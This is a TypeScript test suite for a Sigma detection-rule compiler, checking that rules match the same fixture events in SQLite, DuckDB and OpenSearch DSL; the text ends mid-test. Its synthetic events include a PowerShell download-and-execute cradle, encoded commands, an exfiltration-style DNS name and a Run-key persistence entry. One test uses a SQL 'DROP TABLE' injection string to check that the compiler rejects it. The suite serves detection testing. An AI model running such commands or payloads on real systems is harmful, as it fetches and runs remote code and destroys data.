// SPDX-License-Identifier: Apache-2.0
/**
 * Comprehensive Unit & Cross-Dialect Parity Tests for `@j-tech-sa/sigma`
 * covering `sqlite`, `duckdb`, and strictly parameterized `opensearch_dsl`.
 */

import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, it } from 'node:test';
import {
  assertRegexEngineCompatibility,
  compileRuleToDialectQuery,
  compileSigma,
  compileSigmaRule,
  compileSigmaRuleToOpenSearchDsl,
  compileSigmaRuleToSql,
  compileSigmaRuleWithPlugin,
  compileValidatedDetectionRule,
  compileValidatedDetectionRuleToOpenSearchDsl,
  createDefaultSchemaRegistry,
  createSqlDialectHooks,
  defineSigmaDialectPlugin,
  DuckDbSigmaEngine,
  type DuckDbSigmaEngineOptions,
  encodeBase64Offsets,
  evaluateOpenSearchDslOnEvent,
  expandWindashVariants,
  getBuiltinDialectPlugin,
  InMemoryOpenSearchDslEngine,
  inspectRegexCompatibility,
  isSigmaError,
  kqlDialectPlugin,
  LEGACY_29COL_OCSF_PROFILE,
  normalizeLogsource,
  type OcsfEventRecord,
  parseCondition,
  parseYamlDocuments,
  qradarAqlDialectPlugin,
  SIGMA_ERROR_CODES,
  type SigmaDetectionRule,
  type SigmaSchemaProfile,
  SigmaSchemaRegistry,
  type SigmaTargetDialect,
  splunkSplDialectPlugin,
  type SqlDialect,
  SqliteSigmaEngine,
  translatePcreToLuceneRegexp,
  validateDetectionRuleObject,
} from '../src/index.js';
import { MAX_NDJSON_LINE_CHARS } from '../src/core/engines/shared.js';

function makeEvent(overrides: OcsfEventRecord & { event_uid: string }): OcsfEventRecord {
  return {
    time: '2026-12-11T10:00:00Z',
    class_uid: 1007,
    category_uid: 1,
    severity_id: 2,
    source_dataset: 'unit-test',
    campaign_id: 'camp-01',
    split: 'test',
    mitre_technique: 'T1059.001',
    event_code: '1',
    logsource_category: 'process_creation',
    logsource_product: 'windows',
    process_name: 'C:\\Windows\\System32\\svchost.exe',
    process_cmd_line: 'svchost.exe -k netsvcs',
    parent_process_name: 'C:\\Windows\\System32\\services.exe',
    parent_cmd_line: 'services.exe',
    original_file_name: 'svchost.exe',
    actor_user_name: 'SYSTEM',
    host_name: 'WS-01',
    src_ip: '10.10.1.50',
    dst_ip: '192.168.50.20',
    dst_port: 443,
    dns_query: null,
    file_path: null,
    reg_key: null,
    reg_details: null,
    script_block: null,
    hashes: null,
    raw_message: 'Standard process creation event',
    ...overrides,
  };
}

const FIXTURE_EVENTS: OcsfEventRecord[] = [
  makeEvent({
    event_uid: 'ev-psh-enc-offset0',
    event_code: '4688',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    process_cmd_line: `powershell.exe -NoProfile -EncodedCommand ${Buffer.from('whoami /all', 'utf8').toString('base64')}`,
    parent_process_name: 'C:\\Windows\\System32\\cmd.exe',
    actor_user_name: 'alice',
    src_ip: '10.20.30.40',
    dst_ip: '172.16.5.9',
    dst_port: 8443,
    raw_message: 'Suspicious encoded PowerShell execution',
  }),
  makeEvent({
    event_uid: 'ev-psh-enc-offset1',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    process_cmd_line: `powershell.exe -e ${Buffer.from('xwhoami /groups', 'utf8').toString('base64')}`,
    parent_process_name: null,
    actor_user_name: 'bob',
    src_ip: '192.168.1.42',
    dst_ip: '203.0.113.10',
    dst_port: 8080,
  }),
  makeEvent({
    event_uid: 'ev-psh-enc-offset2',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    process_cmd_line: `powershell.exe /enc ${Buffer.from('xxwhoami', 'utf8').toString('base64')}`,
    parent_process_name: 'C:\\Windows\\System32\\explorer.exe',
    actor_user_name: 'bob',
    src_ip: '192.168.1.200',
  }),
  makeEvent({
    event_uid: 'ev-windash-emdash',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    process_cmd_line: 'powershell.exe \u2014enc ZWNobyBoaQ== \u2015nop',
    actor_user_name: 'charlie',
    src_ip: 'fe80::1',
  }),
  makeEvent({
    event_uid: 'ev-cased-upper',
    process_name: 'C:\\Temp\\Beacon.EXE',
    process_cmd_line: 'Beacon.EXE --Mode=Stealth_100%_Real',
    file_path: 'C:\\Temp\\foo[bar]*baz?.dll',
    actor_user_name: 'Admin_User',
    src_ip: '::1',
    raw_message: 'Line1\nLine2 SECRET_TOKEN_42',
  }),
  makeEvent({
    event_uid: 'ev-cased-lower',
    process_name: 'C:\\Temp\\beacon.exe',
    process_cmd_line: 'beacon.exe --mode=stealth_100%_real',
    file_path: 'C:\\Temp\\foo[bar]XbazY.dll',
    actor_user_name: 'admin_user',
    src_ip: 'fc00::dead:beef',
    raw_message: 'Line1\nLine2 secret_token_42',
  }),
  makeEvent({
    event_uid: 'ev-reg-set',
    logsource_category: 'registry_event',
    class_uid: 201001,
    event_code: '13',
    reg_key: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater',
    reg_details: 'C:\\Users\\Public\\evil.exe',
  }),
  makeEvent({
    event_uid: 'ev-ps-script',
    logsource_category: 'ps_script',
    class_uid: 1009,
    event_code: '4104',
    script_block: 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.5/a.ps1")',
  }),
  makeEvent({
    event_uid: 'ev-dns-tunnel',
    logsource_category: 'dns_query',
    class_uid: 4003,
    event_code: '22',
    dns_query: 'a1b2c3d4.exfil.evil.example',
    dst_port: 53,
  }),
  makeEvent({
    event_uid: 'ev-image-load',
    logsource_category: 'image_load',
    class_uid: 1005,
    event_code: '7',
    file_path: 'C:\\Windows\\System32\\amsi.dll',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
  }),
  makeEvent({
    event_uid: 'ev-auth-1',
    time: '2026-12-11T10:04:40Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_alice',
    src_ip: '198.51.100.11',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-2',
    time: '2026-12-11T10:04:50Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_alice',
    src_ip: '198.51.100.12',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-3',
    time: '2026-12-11T10:05:05Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_alice',
    src_ip: '198.51.100.13',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-4',
    time: '2026-12-11T10:05:20Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_alice',
    src_ip: '198.51.100.14',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-5',
    time: '2026-12-11T10:05:40Z',
    logsource_category: 'authentication',
    event_code: '4624',
    actor_user_name: 'target_alice',
    src_ip: '198.51.100.14',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-dave-1',
    time: '2026-12-11T10:00:00Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_dave',
    src_ip: '198.51.100.99',
    host_name: 'DC-01',
  }),
  makeEvent({
    event_uid: 'ev-auth-dave-2',
    time: '2026-12-11T10:01:00Z',
    logsource_category: 'authentication',
    event_code: '4625',
    actor_user_name: 'target_dave',
    src_ip: '198.51.100.99',
    host_name: 'DC-01',
  }),
];

describe('J-Sigma @j-tech-sa/sigma Compiler & 3-Dialect Parity', () => {
  let sqliteEngine: SqliteSigmaEngine;
  let duckEngine: DuckDbSigmaEngine;
  let dslEngine: InMemoryOpenSearchDslEngine;

  before(async () => {
    sqliteEngine = new SqliteSigmaEngine();
    sqliteEngine.loadEvents(FIXTURE_EVENTS);

    duckEngine = await DuckDbSigmaEngine.create({ threads: 1 });
    await duckEngine.loadEvents(FIXTURE_EVENTS);

    dslEngine = new InMemoryOpenSearchDslEngine();
    dslEngine.loadEvents(FIXTURE_EVENTS);
  });

  after(() => {
    sqliteEngine.close();
    duckEngine.close();
  });

  async function assertAllThreeDialectsMatch(yaml: string, expectedUids: string[]) {
    const sComp = compileSigmaRuleToSql(yaml, { dialect: 'sqlite' });
    const dComp = compileSigmaRuleToSql(yaml, { dialect: 'duckdb' });
    const oComp = compileSigmaRuleToOpenSearchDsl(yaml);

    assert.equal(sComp.valid, true, `SQLite compile error: ${sComp.errors.join('; ')}`);
    assert.equal(dComp.valid, true, `DuckDB compile error: ${dComp.errors.join('; ')}`);
    assert.equal(oComp.valid, true, `OpenSearch DSL compile error: ${oComp.errors.join('; ')}`);
    assert.ok(oComp.compiledQueryJson, 'compiledQueryJson must be populated');

    const sSet = [...sqliteEngine.evaluateRule(sComp).matchedEventUids].sort();
    const dSet = [...(await duckEngine.evaluateRule(dComp)).matchedEventUids].sort();
    const oSet = [...dslEngine.evaluateRule(oComp).matchedEventUids].sort();
    const exp = [...expectedUids].sort();

    assert.deepEqual(sSet, exp, `SQLite mismatch for '${sComp.title}'`);
    assert.deepEqual(dSet, exp, `DuckDB mismatch for '${dComp.title}'`);
    assert.deepEqual(oSet, exp, `OpenSearch DSL mismatch for '${oComp.title}'`);
    return { sComp, dComp, oComp };
  }

  it('enforces offline WAN guard during tests', () => {
    const guard = (globalThis as Record<string, unknown>)['__JSIGMA_WAN_GUARD__'] as
      | { active: boolean; getWanEgressBytes: () => number }
      | undefined;
    assert.ok(guard?.active);
    assert.equal(guard.getWanEgressBytes(), 0);
  });

  it('compiles contains, startswith, endswith, all, and escaped wildcards across 3 dialects', async () => {
    const ruleYaml = `
title: Encoded PowerShell With All
id: rule-mod-basic-01
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains|all:
      - 'powershell'
      - '-NoProfile'
  condition: selection
`;
    const { oComp } = await assertAllThreeDialectsMatch(ruleYaml, ['ev-psh-enc-offset0']);
    const dslJson = JSON.stringify(oComp.compiledQueryJson);
    assert.match(dslJson, /"wildcard"/);
    assert.match(dslJson, /"case_insensitive":true/);

    const escapedWildcardYaml = `
title: Escaped Literal Wildcard and Percent
id: rule-mod-escaped-02
logsource:
  category: process_creation
  product: windows
detection:
  sel_pct:
    CommandLine|contains: '100%_'
  sel_lit_star:
    TargetFilename|contains: '\\*baz\\?'
  condition: sel_pct and sel_lit_star
`;
    await assertAllThreeDialectsMatch(escapedWildcardYaml, ['ev-cased-upper']);

    const unescapedWildcardYaml = `
title: Unescaped Sigma Wildcard ? and *
id: rule-mod-wildcard-03
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    TargetFilename: '*\\foo[bar]?baz?.dll'
  condition: selection
`;
    await assertAllThreeDialectsMatch(unescapedWildcardYaml, ['ev-cased-upper', 'ev-cased-lower']);
  });

  it('emits prefix, term/terms, and case_insensitive flags accurately', async () => {
    const casedYaml = `
title: Case-Sensitive Beacon Execution
id: rule-cased-01
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith|cased: '\\Beacon.EXE'
    CommandLine|startswith|cased: 'Beacon.EXE'
    User|cased: 'Admin_User'
  condition: selection
`;
    const { oComp } = await assertAllThreeDialectsMatch(casedYaml, ['ev-cased-upper']);
    const dslStr = JSON.stringify(oComp.compiledQueryJson);
    assert.match(dslStr, /"prefix"/);
    assert.match(dslStr, /"case_insensitive":false/);

    const termsYaml = `
title: Multi-Value EventID Terms
id: rule-terms-02
logsource:
  product: windows
detection:
  selection:
    EventID:
      - '4688'
      - '4624'
  condition: selection
`;
    const { oComp: termsRes } = await assertAllThreeDialectsMatch(termsYaml, ['ev-psh-enc-offset0', 'ev-auth-5']);
    assert.match(JSON.stringify(termsRes.compiledQueryJson), /"terms":\{"event_code":\["4688","4624"\]\}/);
  });

  it('translates PCRE regexes to Lucene regexp cleanly across 3 dialects', async () => {
    const regexYaml = `
title: Regex PCRE-to-Lucene Parity
id: rule-re-01
logsource:
  category: process_creation
  product: windows
detection:
  sel_anchored:
    CommandLine|re|i: '^beacon\\.exe\\s+--mode=(?:stealth|loud)_\\d+%_real$'
  sel_multiline:
    Message|re: '(?is)line1\\nline2\\s+secret_token_\\d+'
  condition: sel_anchored and sel_multiline
`;
    const { oComp } = await assertAllThreeDialectsMatch(regexYaml, ['ev-cased-upper', 'ev-cased-lower']);
    const dslStr = JSON.stringify(oComp.compiledQueryJson);
    assert.match(dslStr, /"regexp"/);
    assert.match(dslStr, /"flags":"NONE"/);
    assert.ok(!dslStr.includes('(?:'), 'Non-capturing (?:) must be translated for Lucene');
  });

  it('supports base64, base64offset, windash, numeric range, exists, null, and IPv4/IPv6 CIDR', async () => {
    const offsets = encodeBase64Offsets('whoami');
    assert.equal(offsets.length, 3);
    const windashVariants = expandWindashVariants(' -enc ');
    assert.ok(windashVariants.some((v) => v.includes('\u2014enc')));

    const b64OffsetYaml = `
title: Base64Offset PowerShell Whoami
id: rule-b64-01
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|base64offset|contains: 'whoami'
  condition: selection
`;
    await assertAllThreeDialectsMatch(b64OffsetYaml, [
      'ev-psh-enc-offset0',
      'ev-psh-enc-offset1',
      'ev-psh-enc-offset2',
    ]);

    const windashYaml = `
title: Windash PowerShell Encoded Flag
id: rule-windash-01
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|windash|contains|all:
      - '-enc'
      - '-nop'
  condition: selection
`;
    await assertAllThreeDialectsMatch(windashYaml, ['ev-psh-enc-offset0', 'ev-windash-emdash']);

    const cidrRangeExistsYaml = `
title: IPv4 + IPv6 CIDR + Range + Exists + Null
id: rule-cidr-01
logsource:
  product: windows
detection:
  sel_v4:
    SourceIp|cidr: '192.168.1.0/25'
    DestinationPort|gte: 443
    ParentImage: null
  sel_v6:
    SourceIp|cidr:
      - '::1/128'
      - 'fe80::/10'
  condition: sel_v4 or sel_v6
`;
    const { oComp } = await assertAllThreeDialectsMatch(cidrRangeExistsYaml, [
      'ev-psh-enc-offset1',
      'ev-windash-emdash',
      'ev-cased-upper',
    ]);
    const dslStr = JSON.stringify(oComp.compiledQueryJson);
    assert.match(dslStr, /"192\.168\.1\.0\/25"/);
    assert.match(dslStr, /"fe80::\/10"/);
    assert.match(dslStr, /"range":\{"dst_port":\{"gte":443\}\}/);
    assert.match(dslStr, /"exists":\{"field":"parent_process_name"\}/);
  });

  it('normalizes Windows registry_set, ps_script, and image_load logsources cleanly', async () => {
    const regYaml = `
title: Registry Run Key Persistence
id: rule-reg-01
logsource:
  category: registry_set
  product: windows
detection:
  selection:
    TargetObject|contains: '\\CurrentVersion\\Run\\'
  condition: selection
`;
    await assertAllThreeDialectsMatch(regYaml, ['ev-reg-set']);

    const imgYaml = `
title: AMSI Image Load
id: rule-img-01
logsource:
  category: image_load
  product: windows
detection:
  selection:
    ImageLoaded|endswith: '\\amsi.dll'
  condition: selection
`;
    await assertAllThreeDialectsMatch(imgYaml, ['ev-image-load']);
  });

  it('blocks unsafe injection payloads across SQLite, DuckDB, and OpenSearch DSL', () => {
    const unsafeFieldRule = `
title: Unsafe SQL Injection Field
logsource:
  product: windows
detection:
  sel:
    "CommandLine; DROP TABLE ocsf_events; --": "whoami"
  condition: sel
`;
    const badRes = compileSigmaRule(unsafeFieldRule, { targetDialect: 'opensearch_dsl' });
    assert.equal(badRes.valid, false);
    assert.ok(badRes.errors.length > 0);
  });

  it('scopes Windows subcategories to exact OCSF event_code across SQLite/DuckDB batch & single, OpenSearch DSL, and dialect plugins', async () => {
    const subcatEvents: OcsfEventRecord[] = [
      makeEvent({
        event_uid: 'ev-ps-4104-benign',
        logsource_category: 'ps_script',
        event_code: '4104',
        script_block: 'Write-Host ok; $host.Name',
      }),
      makeEvent({
        event_uid: 'ev-ps-4103-module',
        logsource_category: 'ps_script',
        event_code: '4103',
        script_block: 'ContextInfo HostApplication=customhost.exe',
      }),
      makeEvent({
        event_uid: 'ev-file-11-create',
        logsource_category: 'file_event',
        event_code: '11',
        file_path: 'C:\\Windows\\Prefetch\\CMD.EXE-1234.pf',
      }),
      makeEvent({
        event_uid: 'ev-file-23-delete',
        logsource_category: 'file_event',
        event_code: '23',
        file_path: 'C:\\Windows\\Prefetch\\CMD.EXE-1234.pf',
      }),
      makeEvent({
        event_uid: 'ev-file-15-ads',
        logsource_category: 'file_event',
        event_code: '15',
        file_path: 'C:\\Users\\Public\\payload.exe:Zone.Identifier',
      }),
      makeEvent({
        event_uid: 'ev-proc-10-access',
        logsource_category: 'process_creation',
        event_code: '10',
        process_name: 'C:\\Tools\\weirdhost.exe',
      }),
      makeEvent({
        event_uid: 'ev-proc-8-crt',
        logsource_category: 'process_creation',
        event_code: '8',
        process_name: 'C:\\Tools\\weirdhost.exe',
      }),
    ];

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(subcatEvents);
      await dk.loadEvents(subcatEvents);
      dsl.loadEvents(subcatEvents);

      const psModuleYaml = `
title: Alternate PowerShell Host Module
id: test-ps-module-4103
logsource:
  product: windows
  category: ps_module
detection:
  sel:
    ScriptBlockText|contains: 'Host'
  condition: sel
`;
      const fileDelYaml = `
title: Prefetch Deletion
id: test-file-delete-23
logsource:
  product: windows
  category: file_delete
detection:
  sel:
    TargetFilename|contains: '\\Prefetch\\'
  condition: sel
`;
      const adsYaml = `
title: ADS Stream Hash
id: test-stream-hash-15
logsource:
  product: windows
  category: create_stream_hash
detection:
  sel:
    TargetFilename|endswith: '.pf'
  condition: sel
`;
      const adsExecYaml = `
title: ADS Stream Hash Match 15 Only
id: test-stream-hash-15-match
logsource:
  product: windows
  category: create_stream_hash
detection:
  sel:
    TargetFilename|contains: ':Zone.Identifier'
  condition: sel
`;
      const crtYaml = `
title: CreateRemoteThread Scoping
id: test-crt-8
logsource:
  product: windows
  category: create_remote_thread
detection:
  sel:
    Image|endswith: '\\weirdhost.exe'
  condition: sel
`;
      const dummyPs = `
title: Dummy PS
id: dummy-ps
logsource:
  product: windows
  category: ps_script
detection:
  sel:
    ScriptBlockText: '__never__'
  condition: sel
`;

      for (const [yaml, expected] of [
        [psModuleYaml, ['ev-ps-4103-module']],
        [fileDelYaml, ['ev-file-23-delete']],
        [adsYaml, []],
        [adsExecYaml, ['ev-file-15-ads']],
        [crtYaml, ['ev-proc-8-crt']],
      ] as const) {
        const cSq = compileSigmaRule(yaml, { targetDialect: 'sqlite' });
        const cDk = compileSigmaRule(yaml, { targetDialect: 'duckdb' });
        const cDsl = compileSigmaRule(yaml, { targetDialect: 'opensearch_dsl' });
        assert.deepEqual(sq.evaluateRule(cSq).matchedEventUids, expected);
        assert.deepEqual((await dk.evaluateRule(cDk)).matchedEventUids, expected);
        assert.deepEqual(dsl.evaluateRule(cDsl).matchedEventUids, expected);
      }

      // Also verify evaluateBatch() multi-rule path preserves event_code subcategory guard
      const cPsModSq = compileSigmaRule(psModuleYaml, { targetDialect: 'sqlite' });
      const cDummySq = compileSigmaRule(dummyPs, { targetDialect: 'sqlite' });
      assert.deepEqual(sq.evaluateBatch([cPsModSq, cDummySq]).matchesByRuleId[cPsModSq.ruleId], [
        'ev-ps-4103-module',
      ]);

      const cPsModDk = compileSigmaRule(psModuleYaml, { targetDialect: 'duckdb' });
      const cDummyDk = compileSigmaRule(dummyPs, { targetDialect: 'duckdb' });
      assert.deepEqual(
        (await dk.evaluateBatch([cPsModDk, cDummyDk])).matchesByRuleId[cPsModDk.ruleId],
        ['ev-ps-4103-module'],
      );

      // Dialect plugin parity checks event_code scoping too
      const splRes = compileSigmaRule(psModuleYaml, { targetDialect: 'sqlite' });
      assert.ok(splRes.valid);
      const pluginRes = (await import('../src/index.js')).compileSigmaRuleWithPlugin(
        psModuleYaml,
        getBuiltinDialectPlugin('splunk_spl')!,
      );
      assert.equal(pluginRes.valid, true);
      assert.match(pluginRes.query, /4103/);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('enforces allowInMemory: true opt-in on explicit :memory: SqliteSigmaEngine', () => {
    assert.throws(
      () => new SqliteSigmaEngine({ dbPath: ':memory:' }),
      /ERR_SIGMA_IN_MEMORY_REQUIRES_OPT_IN/,
    );
    assert.throws(
      () => new SqliteSigmaEngine({ dbPath: 'file::memory:?cache=shared' }),
      /ERR_SIGMA_INVALID_DB_PATH/,
    );
    const optIn = new SqliteSigmaEngine({ dbPath: ':memory:', allowInMemory: true });
    optIn.close();
  });

  it('enforces sqlFallbackDialect and non-empty SQL across SqliteSigmaEngine and DuckDbSigmaEngine', async () => {
    const ruleYaml = `
title: Dialect Fallback Enforcement
id: rule-fallback-guard-01
logsource:
  category: process_creation
  product: windows
detection:
  sel:
    CommandLine|contains: NoProfile
  condition: sel
`;
    const dslWithDuckFallback = compileSigmaRule(ruleYaml, {
      targetDialect: 'opensearch_dsl',
      sqlFallbackDialect: 'duckdb',
    });
    const dslWithSqliteFallback = compileSigmaRule(ruleYaml, {
      targetDialect: 'opensearch_dsl',
      sqlFallbackDialect: 'sqlite',
    });
    assert.equal(dslWithDuckFallback.sqlFallbackDialect, 'duckdb');
    assert.equal(dslWithSqliteFallback.sqlFallbackDialect, 'sqlite');

    // Mismatched sqlFallbackDialect must fail closed on both single and batch eval
    assert.throws(
      () => sqliteEngine.evaluateRule(dslWithDuckFallback),
      /ERR_SIGMA_DIALECT_MISMATCH/,
    );
    assert.throws(
      () => sqliteEngine.evaluateBatch([dslWithDuckFallback]),
      /ERR_SIGMA_DIALECT_MISMATCH/,
    );
    await assert.rejects(
      () => duckEngine.evaluateRule(dslWithSqliteFallback),
      /ERR_SIGMA_DIALECT_MISMATCH/,
    );
    await assert.rejects(
      () => duckEngine.evaluateBatch([dslWithSqliteFallback]),
      /ERR_SIGMA_DIALECT_MISMATCH/,
    );

    // Matching sqlFallbackDialect evaluates cleanly
    assert.equal(sqliteEngine.evaluateRule(dslWithSqliteFallback).matchedCount, 1);
    assert.equal((await duckEngine.evaluateRule(dslWithDuckFallback)).matchedCount, 1);

    // Unset sqlFallbackDialect or empty SQL must reject
    const unsetFallback = { ...dslWithSqliteFallback, sqlFallbackDialect: undefined };
    assert.throws(() => sqliteEngine.evaluateRule(unsetFallback), /ERR_SIGMA_DIALECT_MISMATCH/);
    await assert.rejects(() => duckEngine.evaluateRule(unsetFallback), /ERR_SIGMA_DIALECT_MISMATCH/);

    const sqCompiled = compileSigmaRuleToSql(ruleYaml, { dialect: 'sqlite' });
    const emptySql = { ...sqCompiled, sql: '   ' };
    assert.throws(() => sqliteEngine.evaluateRule(emptySql), /ERR_SIGMA_DIALECT_MISMATCH/);
    const dkCompiled = compileSigmaRuleToSql(ruleYaml, { dialect: 'duckdb' });
    await assert.rejects(
      () => duckEngine.evaluateRule({ ...dkCompiled, sql: '' }),
      /ERR_SIGMA_DIALECT_MISMATCH/,
    );
  });

  function createSeededPrng(seed: number): () => number {
    let state = seed >>> 0;
    return () => {
      state = (state + 0x6d2b79f5) >>> 0;
      let t = Math.imul(state ^ (state >>> 15), 1 | state);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }

  function buildPrngCorpusAndRules(): {
    events: OcsfEventRecord[];
    rules: string[];
  } {
    const rand = createSeededPrng(0x20261215);
    const pick = <T>(arr: readonly T[]): T => arr[Math.floor(rand() * arr.length)]!;

    const images = [
      'C:\\Windows\\System32\\cmd.exe',
      'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      'C:\\Tools\\probe_100%.exe',
      '/usr/bin/python3',
    ] as const;
    const cmdLines = [
      'cmd.exe /c whoami /all',
      `powershell.exe -NoProfile -enc ${Buffer.from('whoami', 'utf8').toString('base64')}`,
      `powershell.exe \u2014enc ${Buffer.from('Awhoami', 'utf8').toString('base64')} /nop`,
      'probe_100%.exe --mode=alpha_100% -v',
      'python3 -c import os',
    ] as const;
    const users = ['alice', 'bob', 'NT AUTHORITY\\SYSTEM', 'secadmin', null] as const;
    const srcIps = ['192.0.2.15', '198.51.100.44', '10.20.30.40', '2001:db8::1', 'fe80::1'] as const;
    const ports = [53, 80, 443, 8080, 8443] as const;

    const events: OcsfEventRecord[] = [];
    for (let i = 0; i < 28; i += 1) {
      const isDns = i >= 20 && i < 24;
      const isLinux = i >= 24;
      const ev: OcsfEventRecord = makeEvent({
        event_uid: `prng-ev-${i}`,
        logsource_product: isLinux ? 'linux' : 'windows',
        logsource_category: isDns ? 'dns_query' : 'process_creation',
        event_code: isDns ? '22' : i % 7 === 0 ? '10' : '1',
        process_name: isLinux ? images[3] : pick(images.slice(0, 3)),
        process_cmd_line: isLinux ? cmdLines[4] : pick(cmdLines.slice(0, 4)),
        parent_process_name: i % 4 === 0 ? null : 'C:\\Windows\\explorer.exe',
        actor_user_name: pick(users),
        src_ip: pick(srcIps),
        dst_port: pick(ports),
        dns_query: isDns ? (i % 2 === 0 ? 'beacon.c2.example' : 'lookup.test.invalid') : null,
        raw_message: i % 3 === 0 ? `alert token-${10 + i} alpha_beta` : `routine host-${i}`,
        event_data: i % 2 === 0 ? `detail stage-${i} gamma` : null,
        unmapped: {
          HasFullTrust: i % 2 === 0 ? 'true' : 'false',
          ErrorCode: i % 5 === 0 ? '-2' : i % 5 === 1 ? '-10' : '100abc',
        },
      });
      events.push(ev);
    }

    const predicateClauses: readonly string[] = [
      "Image|endswith: '\\cmd.exe'",
      "Image|contains|cased: 'PowerShell'",
      "CommandLine|contains: '100%'",
      "CommandLine|windash|contains: '-enc'",
      "CommandLine|base64offset|contains: 'whoami'",
      "CommandLine|re|i: '^probe_100%\\.exe\\s+--mode=alpha'",
      "User|neq: 'NT AUTHORITY\\\\SYSTEM'",
      'ParentImage|exists: false',
      'ParentImage: null',
      "SourceIp|cidr: '192.0.2.0/24'",
      "SourceIp|cidr: '2001:db8::/32'",
      'DestinationPort|gte: 443',
      'DestinationPort|lt: 1024',
      "HasFullTrust: 'true'",
      'ErrorCode|gt: -5',
      "Message|re: 'token-[0-9]+'",
    ];

    const rules: string[] = [];
    for (let r = 0; r < 30; r += 1) {
      const useDns = r % 6 === 5;
      const useLinux = r % 7 === 6 && !useDns;
      const product = useLinux ? 'linux' : 'windows';
      const category = useDns ? 'dns_query' : r % 5 === 4 ? 'process_access' : 'process_creation';

      const sel0 = useDns
        ? `QueryName|endswith: '${r % 2 === 0 ? '.example' : '.invalid'}'`
        : pick(predicateClauses);
      const sel1 = pick(predicateClauses);
      const sel2 = pick(predicateClauses);

      const mode = r % 5;
      let detectionBlock = '';
      if (mode === 0) {
        detectionBlock = `  sel_a:\n    ${sel0}\n  sel_b:\n    ${sel1}\n  condition: sel_a and sel_b`;
      } else if (mode === 1) {
        detectionBlock = `  sel_a:\n    ${sel0}\n  sel_b:\n    ${sel1}\n  condition: sel_a or not sel_b`;
      } else if (mode === 2) {
        detectionBlock = `  sel_a:\n    ${sel0}\n  sel_b:\n    ${sel1}\n  sel_c:\n    ${sel2}\n  condition: 1 of sel_*`;
      } else if (mode === 3) {
        detectionBlock = `  sel_a:\n    ${sel0}\n  sel_b:\n    ${sel1}\n  condition: all of sel_*`;
      } else {
        detectionBlock = `  sel_kw:\n    '|contains|all':\n      - 'alert'\n      - 'gamma'\n  sel_a:\n    ${sel0}\n  condition: sel_kw or sel_a`;
      }

      rules.push(`title: PRNG Generated Parity Rule ${r}
id: prng-parity-${r}
logsource:
  product: ${product}
  category: ${category}
detection:
${detectionBlock}
`);
    }

    return { events, rules };
  }

  it('maintains 3-engine evaluateRule() parity across 30 deterministic PRNG-generated Sigma rules', async () => {
    const { events, rules } = buildPrngCorpusAndRules();
    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(events);
      await dk.loadEvents(events);
      dsl.loadEvents(events);

      let nonEmptyRuleHits = 0;
      for (const yaml of rules) {
        const cSq = compileSigmaRule(yaml, { targetDialect: 'sqlite' });
        const cDk = compileSigmaRule(yaml, { targetDialect: 'duckdb' });
        const cDsl = compileSigmaRule(yaml, { targetDialect: 'opensearch_dsl' });
        assert.equal(cSq.valid, true, cSq.errors.join('; '));
        assert.equal(cDk.valid, true, cDk.errors.join('; '));
        assert.equal(cDsl.valid, true, cDsl.errors.join('; '));

        const sUids = [...sq.evaluateRule(cSq).matchedEventUids].sort();
        const dUids = [...(await dk.evaluateRule(cDk)).matchedEventUids].sort();
        const oUids = [...dsl.evaluateRule(cDsl).matchedEventUids].sort();
        assert.deepEqual(dUids, sUids, `DuckDB single-eval mismatch on ${cSq.ruleId}`);
        assert.deepEqual(oUids, sUids, `OpenSearch DSL single-eval mismatch on ${cSq.ruleId}`);
        if (sUids.length > 0) nonEmptyRuleHits += 1;
      }
      assert.ok(nonEmptyRuleHits >= 15, `Expected >= 15 PRNG rules to hit events (got ${nonEmptyRuleHits})`);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('maintains 3-engine evaluateBatch() parity across the 30 deterministic PRNG-generated Sigma rules', async () => {
    const { events, rules } = buildPrngCorpusAndRules();
    const sqRules = rules.map((y) => compileSigmaRule(y, { targetDialect: 'sqlite' }));
    const dkRules = rules.map((y) => compileSigmaRule(y, { targetDialect: 'duckdb' }));
    const dslRules = rules.map((y) => compileSigmaRule(y, { targetDialect: 'opensearch_dsl' }));

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 2 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(events);
